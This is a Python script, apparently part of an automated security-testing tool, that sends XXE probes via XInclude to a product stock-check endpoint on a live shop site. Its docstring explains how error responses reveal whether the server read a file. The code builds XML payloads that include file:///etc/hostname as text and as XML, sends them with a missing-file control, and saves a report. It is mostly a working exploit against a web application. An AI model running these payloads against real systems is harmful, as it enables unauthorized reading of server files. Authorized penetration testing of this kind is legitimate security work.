"""The one XXE mechanism left: XInclude, and a differential that does not
depend on the (random) stock figure.

Round 12 closed the DOCTYPE entity route: internal entities expand, external
ones resolve to nothing, parameter entities are refused outright, and the
answer body is a random number so no blind oracle exists. XInclude is a
different processor hook (a namespaced element, not a DTD), so a WAF that
blocks `<!ENTITY %` says nothing about it.

The differential: an excluded missing resource is a hard error in every XInclude
implementation, while a successfully included file just becomes element text.
`parse="text"` of /etc/hostname therefore turns storeId into a non-numeric
string (the endpoint says "Store ID must be a number"), `parse="xml"` of a
non-XML file is a fatal parse error, and a missing href is a different message
again — three distinguishable outcomes, no OAST, no content echoed.
"""
from __future__ import annotations

import json
import sys
import urllib.error
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

UA = "Udjat/1.2 (authorized verifier; gated XInclude differential)"
URL = "https://ginandjuice.shop/catalog/product/stock"
XI = "http://www.w3.org/2001/XInclude"
MISSING = "file:///nonexistent-udjat-round13-probe"
OUT = Path("labs/real-world/gj-r13")


def body(store_inner: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<stockCheck><productId>1</productId>'
        f'<storeId xmlns:xi="{XI}">{store_inner}</storeId></stockCheck>\n'
    ).encode()


def send(payload: bytes, reason: str) -> tuple[int | None, str]:
    if not mutation.permit("POST", URL, payload, reason):
        raise SystemExit("refused by the mutation gate")
    req = urllib.request.Request(
        URL, data=payload, method="POST",
        headers={"Content-Type": "application/xml", "User-Agent": UA})
    try:
        with urllib.request.urlopen(req, timeout=25) as resp:
            return resp.status, resp.read(3000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(3000).decode("utf-8", "replace")


CASES = (
    ("include_text", f'<xi:include href="file:///etc/hostname" parse="text"/>',
     "XXE via XInclude: include /etc/hostname as text (differential, no echo)"),
    ("include_missing", f'<xi:include href="{MISSING}" parse="text"/>',
     "XXE via XInclude control: missing resource must error differently"),
    ("include_xml", '<xi:include href="file:///etc/hostname" parse="xml"/>',
     "XXE via XInclude: parse a non-XML file as XML (fatal if processor runs)"),
)

report = {}
for label, inner, reason in CASES:
    status, text = send(body(inner), reason)
    flat = " ".join(text.split())
    report[label] = {"status": status, "len": len(text), "body": flat[:300]}
    print(f"{label:16s} {status} {len(text):5d} {flat[:160]!r}")

OUT.mkdir(parents=True, exist_ok=True)
(OUT / "xxe-xinclude.json").write_text(json.dumps(report, indent=2),
                                       encoding="utf-8")
